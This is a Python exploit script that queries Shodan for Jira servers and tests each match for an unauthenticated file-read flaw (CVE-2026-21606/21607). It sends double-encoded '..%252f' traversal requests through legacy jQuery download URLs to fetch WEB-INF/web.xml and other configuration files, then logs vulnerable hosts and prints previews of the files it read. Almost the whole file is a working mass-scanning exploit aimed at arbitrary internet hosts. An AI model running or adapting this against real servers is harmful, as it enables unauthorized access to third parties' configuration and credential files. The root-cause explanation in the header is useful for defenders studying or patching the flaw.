#!/usr/bin/env python3
#
# jira-lfi.py
# Search SHODAN for Jira servers and test CVE-2026-21606 / CVE-2026-21607:
# unauthenticated file read in Jira Software Data Center.
#
# The bundled issue-collector plugin registers a servlet filter, the "Legacy
# jQuery provider", for two legacy jQuery URLs under /download. For any request
# whose path contains one of them, the filter builds a forward target from the
# request path (legacy URL replaced by its replacement, five segments below the
# web application root) and calls request.getRequestDispatcher(target).forward().
# The rest of the path is attacker-controlled and Tomcat URL-decodes and
# normalises the target while dispatching, so a double-encoded "..%252f" walks
# out of /download to any file of the Jira web application — WEB-INF included —
# without credentials.
#
# Affected versions: 10.3.26 and 11.3.12. Fixed in 10.3.27 and 11.3.13.
# Based on the BishopFox playbooks PoC.
#
# Author: random_robbie

import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from common import get_api_key, http_url, open_output

# Optionally hardcode your Shodan API key here, or leave empty to use $SHODAN_API_KEY
API_KEY = ""

import shodan
import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

# Configuration
SEARCH_FOR = 'http.component:jira'

# The two legacy jQuery URLs the filter matches on. Either can carry the
# traversal; the filter forwards both to /download/contextbatch/js/<key>/batch.js.
LEGACY_URLS = [
    "/download/resources/com.atlassian.plugins.jquery:jquery/jquery.js",
    "/download/batch/com.atlassian.plugins.jquery:jquery/com.atlassian.plugins.jquery:jquery.js",
]
HOPS = 5

# File to read, relative to the Jira web application root.
FILE = "WEB-INF/web.xml"

# Content markers used to confirm the body really is the requested file.
MARKERS = {
    "web.xml": b"<web-app",
    "seraph-config.xml": b"<security-config",
    "entityengine.xml": b"<entity-engine",
    "jira-application.properties": b"# Do not modify",
    "jpm.xml": b"<jira-properties",
    "package.json": b'"name":',
    ".jar": b"PK\x03\x04",
}

session = requests.Session()


def encode_target(target):
    """Encode a web application root-relative path so it survives two URL-decode steps."""
    out = []
    for byte in target.strip("/").encode("utf-8"):
        ch = chr(byte)
        if (ch.isascii() and ch.isalnum()) or ch in "-._~":
            out.append(ch)
        else:
            out.append("%%25%02X" % byte)
    return "".join(out)


def exploit_path(legacy, file_path):
    """Build the request path: legacy URL, parent hops, then the encoded file."""
    return "%s/%s%s" % (legacy, "..%252f" * HOPS, encode_target(file_path))


def marker_for(file_path):
    """Return the expected content marker for a file name, or None if unknown."""
    for suffix, marker in MARKERS.items():
        if file_path.endswith(suffix):
            return marker
    return None


def grab_file(IP, PORT, SCHEME, FILE_PATH):
    """Try both legacy URLs against one host and save it when the file comes back."""
    print("[*] Testing: " + IP + " on Port: " + PORT + "[*]\n")
    base = http_url(IP, PORT, scheme=SCHEME)
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
        "Connection": "close",
        "Accept": "*/*",
    }
    marker = marker_for(FILE_PATH)
    try:
        for legacy in LEGACY_URLS:
            response = session.get(base + exploit_path(legacy, FILE_PATH), headers=headers, timeout=15, verify=False)
            if response.status_code != 200:
                continue
            if marker is not None and marker not in response.content:
                continue
            if marker is None:
                # Unknown file type: make sure the server did not simply serve
                # the legacy jQuery script itself instead of the requested file.
                control = session.get(base + legacy, headers=headers, timeout=15, verify=False)
                if control.status_code == 200 and control.content == response.content:
                    continue
            text_file = open_output("cfg/jira-lfi.cfg", "a")
            text_file.write(base + "\n")
            text_file.close()
            print("[*] Jira LFI... Found [*]\n")
            preview = "".join(chr(b) if 32 <= b < 127 else "." for b in response.content[:200])
            print("[*] " + FILE_PATH + " -> " + preview + "\n")
            return
        print("[*] Not Vulnerable [*]\n ")
    except KeyboardInterrupt:
        print("Ctrl-c pressed ...")
        sys.exit(1)
    except Exception as e:
        print(e)
        print("[*] Nothing Found on IP: " + IP + " [*]\n")


def main():
    # Setup the api
    api = shodan.Shodan(get_api_key(API_KEY))

    # Perform the search
    result = api.search(SEARCH_FOR)

    # Loop through the matches and test each host
    for service in result['matches']:
        IP = service['ip_str']
        PORT = str(service['port'])
        SCHEME = "https" if service.get('ssl') or PORT in ("443", "8443") else "http"
        grab_file(IP, PORT, SCHEME, FILE)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("Ctrl-c pressed ...")
        sys.exit(1)
    except Exception as e:
        print('Error: %s' % e)
        sys.exit(1)
